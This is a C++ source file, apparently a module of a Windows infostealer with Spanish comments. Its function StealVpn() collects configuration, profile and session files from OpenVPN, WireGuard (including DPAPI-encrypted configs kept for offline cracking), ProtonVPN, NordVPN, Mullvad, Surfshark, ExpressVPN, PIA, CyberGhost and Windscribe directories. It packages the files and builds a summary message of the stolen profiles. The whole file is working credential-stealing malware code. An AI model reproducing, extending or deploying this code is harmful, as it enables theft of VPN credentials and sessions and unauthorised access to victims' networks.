#include "vpn.h"
#include "../utils/str.h"
#include <windows.h>
#include <filesystem>
#include <fstream>
#include <algorithm>
#include <cctype>
#include <set>

namespace fs = std::filesystem;

static const size_t kMaxFile = 2 * 1024 * 1024;
static const uint64_t kMaxTotal = 20 * 1024 * 1024;
static const int kMaxFiles = 64;

static std::string VEnv(const wchar_t* name) {
    wchar_t b[32767];
    DWORD n = GetEnvironmentVariableW(name, b, 32767);
    if (!n || n >= 32767) return {};
    return WideToUtf8(std::wstring(b, n));
}
static std::string VLower(std::string s) {
    for (auto& c : s) c = (char)tolower((unsigned char)c);
    return s;
}
static std::string VTrim(const std::string& s) {
    size_t a = 0, b = s.size();
    while (a < b && (unsigned char)s[a] <= 0x20) a++;
    while (b > a && (unsigned char)s[b - 1] <= 0x20) b--;
    return s.substr(a, b - a);
}
static std::string VClean(std::string s) {
    for (auto& c : s) {
        if (c == '\r' || c == '\n' || c == '\t') c = ' ';
        else if ((unsigned char)c < 0x20) c = ' ';
    }
    std::string o;
    bool sp = true;
    for (char c : s) {
        if (c == ' ') { if (!sp) o += c; sp = true; }
        else { o += c; sp = false; }
    }
    while (!o.empty() && o.front() == ' ') o.erase(o.begin());
    while (!o.empty() && o.back() == ' ') o.pop_back();
    if (o.size() > 160) o.resize(160);
    return o;
}
static bool VHasFile(const std::string& p) {
    std::error_code ec;
    return fs::is_regular_file(p, ec);
}
static bool VIsDir(const std::string& p) {
    std::error_code ec;
    return fs::is_directory(p, ec);
}
static std::string VSafe(std::string s) {
    for (auto& c : s) {
        bool ok = (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
                  (c >= '0' && c <= '9') || c == '-' || c == '_' || c == '.';
        if (!ok) c = '_';
    }
    if (s.empty()) s = "_";
    if (s.size() > 80) s.resize(80);
    return s;
}

struct VCtx {
    VpnOut* o = nullptr;
    uint64_t total = 0;
    std::set<std::string> seen;
};

static void VProfile(VCtx& c, const std::string& p) {
    std::string t = VClean(p);
    if (t.empty() || t.size() > 120) return;
    if (c.o->profiles.size() >= 24) return;
    if (std::find(c.o->profiles.begin(), c.o->profiles.end(), t) == c.o->profiles.end())
        c.o->profiles.push_back(t);
}

static void VAddBuf(VCtx& c, const std::string& rel, const uint8_t* d, size_t n) {
    if (n == 0 || n > kMaxFile) return;
    if ((int)c.o->files.size() >= kMaxFiles) return;
    if (c.total + n > kMaxTotal) return;
    if (c.seen.count(rel)) return;
    c.seen.insert(rel);
    VpnFile f;
    f.rel = rel;
    f.data.assign(d, d + n);
    c.total += n;
    c.o->files.push_back(std::move(f));
    c.o->found = true;
}

static void VAddFile(VCtx& c, const std::string& full, const std::string& rel) {
    if (full.empty() || !VHasFile(full)) return;
    std::error_code ec;
    auto sz = fs::file_size(full, ec);
    if (ec || sz == 0 || sz > kMaxFile) return;
    std::ifstream f(full, std::ios::binary);
    if (!f) return;
    std::string b((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
    if (b.empty()) return;
    VAddBuf(c, rel, (const uint8_t*)b.data(), b.size());
}

// Extrae lineas "remote host [port]" de un .ovpn para el preview
static void VParseOvpn(VCtx& c, const std::string& tag, const std::vector<uint8_t>& data) {
    size_t n = data.size() > 256 * 1024 ? 256 * 1024 : data.size();
    bool text = true;
    for (size_t i = 0; i < n && i < 4096; i++) if (data[i] == 0) { text = false; break; }
    if (!text) return;
    std::string s((const char*)data.data(), n);
    size_t i = 0;
    int got = 0;
    while (i < s.size() && got < 4) {
        size_t j = s.find('\n', i);
        std::string ln = VTrim((j == std::string::npos) ? s.substr(i) : s.substr(i, j - i));
        i = (j == std::string::npos) ? s.size() : j + 1;
        if (ln.empty() || ln[0] == '#' || ln[0] == ';') continue;
        std::string low = VLower(ln);
        if (low.rfind("remote ", 0) == 0) {
            std::string rest = VTrim(ln.substr(7));
            // quita comentarios inline
            size_t h = rest.find('#');
            if (h != std::string::npos) rest = VTrim(rest.substr(0, h));
            VProfile(c, tag + ": remote " + VClean(rest));
            got++;
        }
    }
}

// Copia un directorio filtrando por extensiones ("" = todas), maxFiles ficheros
static void VDir(VCtx& c, const std::string& dir, const std::string& zipPre,
                 bool recursive, int maxFiles, const char** exts, int nexts,
                 const std::string& tag) {
    if (!VIsDir(dir)) return;
    std::error_code ec;
    int n = 0;
    auto take = [&](const fs::path& p) -> bool {
        if (n >= maxFiles || c.total >= kMaxTotal) return false;
        std::string fn;
        try { fn = p.filename().string(); } catch (...) { return true; }
        if (fn.empty() || fn[0] == '.') return true;
        std::string ext;
        try { ext = VLower(p.extension().string()); } catch (...) { ext.clear(); }
        if (nexts > 0) {
            bool ok = false;
            for (int k = 0; k < nexts; k++) if (ext == exts[k]) { ok = true; break; }
            // .conf.dpapi tiene extension ".dpapi": aceptarlo si se pide .conf o .dpapi
            if (!ok && ext == ".dpapi") {
                std::string full = VLower(fn);
                if (full.size() >= 5 && full.compare(full.size() - 5, 5, ".dpapi") == 0)
                    ok = true;
            }
            if (!ok) return true;
        }
        std::string full;
        try { full = p.string(); } catch (...) { return true; }
        std::error_code ec3;
        auto sz = fs::file_size(p, ec3);
        if (ec3 || sz == 0 || sz > kMaxFile) return true;
        std::ifstream f(full, std::ios::binary);
        if (!f) return true;
        std::string b((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
        if (b.empty()) return true;
        std::vector<uint8_t> vb(b.begin(), b.end());
        std::string rel = zipPre + "/" + VSafe(fn);
        size_t before = c.o->files.size();
        VAddBuf(c, rel, vb.data(), vb.size());
        if (c.o->files.size() > before) {
            if (ext == ".ovpn" || ext == ".conf" || ext == ".dpapi")
                VParseOvpn(c, tag, vb);
            else if (!tag.empty())
                VProfile(c, tag + ": " + fn);
            n++;
        }
        return true;
    };
    if (recursive) {
        fs::recursive_directory_iterator it(dir, ec);
        if (ec) return;
        for (auto& e : it) {
            std::error_code ec2;
            bool reg = false;
            try { reg = e.is_regular_file(ec2); } catch (...) { reg = false; }
            if (!reg || ec2) continue;
            if (!take(e.path())) break;
        }
    } else {
        fs::directory_iterator it(dir, ec);
        if (ec) return;
        for (auto& e : it) {
            std::error_code ec2;
            if (!e.is_regular_file(ec2) || ec2) continue;
            if (!take(e.path())) break;
        }
    }
}

VpnOut StealVpn() {
    VpnOut o;
    VCtx c;
    c.o = &o;
    try {
        std::string home = VEnv(L"USERPROFILE");
        std::string appdata = VEnv(L"APPDATA");
        std::string local = VEnv(L"LOCALAPPDATA");
        std::string prog = VEnv(L"ProgramFiles");
        static const char* kCfg[] = {".ovpn", ".conf", ".json", ".config", ".dat", ".dpapi", ".ini", ".xml"};

        // OpenVPN
        if (!home.empty()) VDir(c, home + "\\OpenVPN\\config", "VPN/OpenVPN-User", false, 16, kCfg, 8, "OpenVPN");
        if (!appdata.empty()) {
            VDir(c, appdata + "\\OpenVPN Connect\\profiles", "VPN/OpenVPN-Connect", false, 16, kCfg, 8, "OpenVPN");
            VDir(c, appdata + "\\OpenVPN Connect", "VPN/OpenVPN-Connect", false, 8, kCfg, 8, "OpenVPN");
        }
        if (!prog.empty()) VDir(c, prog + "\\OpenVPN\\config", "VPN/OpenVPN-Prog", false, 16, kCfg, 8, "OpenVPN");

        // WireGuard (los .conf.dpapi van cifrados DPAPI, se guardan raw para offline)
        if (!local.empty()) VDir(c, local + "\\WireGuard\\Data\\Configurations", "VPN/WireGuard", false, 16, kCfg, 8, "WireGuard");
        if (!appdata.empty()) VDir(c, appdata + "\\WireGuard", "VPN/WireGuard-App", false, 8, kCfg, 8, "WireGuard");
        if (!prog.empty()) VDir(c, prog + "\\WireGuard\\Data\\Configurations", "VPN/WireGuard-Prog", false, 16, kCfg, 8, "WireGuard");

        // ProtonVPN / NordVPN / Mullvad / Surfshark / otros (jsons con sesiones)
        if (!local.empty()) {
            VDir(c, local + "\\ProtonVPN", "VPN/ProtonVPN", false, 8, kCfg, 8, "ProtonVPN");
            VDir(c, local + "\\NordVPN", "VPN/NordVPN", true, 8, kCfg, 8, "NordVPN");
            VDir(c, local + "\\Mullvad VPN", "VPN/Mullvad", false, 8, kCfg, 8, "Mullvad");
            VDir(c, local + "\\Surfshark", "VPN/Surfshark", false, 8, kCfg, 8, "Surfshark");
            VDir(c, local + "\\ExpressVPN", "VPN/ExpressVPN", false, 8, kCfg, 8, "ExpressVPN");
            VDir(c, local + "\\Private Internet Access", "VPN/PIA", false, 8, kCfg, 8, "PIA");
        }
        if (!appdata.empty()) {
            VDir(c, appdata + "\\ProtonVPN", "VPN/ProtonVPN-App", false, 8, kCfg, 8, "ProtonVPN");
            VDir(c, appdata + "\\Surfshark", "VPN/Surfshark-App", false, 8, kCfg, 8, "Surfshark");
            VDir(c, appdata + "\\CyberGhost", "VPN/CyberGhost", false, 8, kCfg, 8, "CyberGhost");
            VDir(c, appdata + "\\PIA", "VPN/PIA-App", false, 8, kCfg, 8, "PIA");
            VDir(c, appdata + "\\Windscribe", "VPN/Windscribe", false, 8, kCfg, 8, "Windscribe");
        }

        o.nfiles = (long)o.files.size();
    } catch (...) {}

    std::string r = "\xF0\x9F\x9B\xA1 VPN \xF0\x9F\x9B\xA1\n";
    if (!o.found && o.files.empty()) {
        r += "  \xE2\x80\xA2 No vpn artefacts found";
    } else {
        r += "  \xE2\x80\xA2 files=" + std::to_string(o.nfiles);
        size_t n = o.profiles.size() > 12 ? 12 : o.profiles.size();
        for (size_t i = 0; i < n; i++) r += "\n  \xE2\x80\xA2 " + VClean(o.profiles[i]);
        if (o.profiles.size() > n)
            r += "\n  \xE2\x80\xA2 ...+" + std::to_string(o.profiles.size() - n) + " more";
        if (o.profiles.empty())
            r += "\n  \xE2\x80\xA2 (" + std::to_string(o.nfiles) + " config files saved)";
    }
    o.summary = r;
    return o;
}

std::string BuildVpnMsg(const VpnOut& v) { return v.summary; }
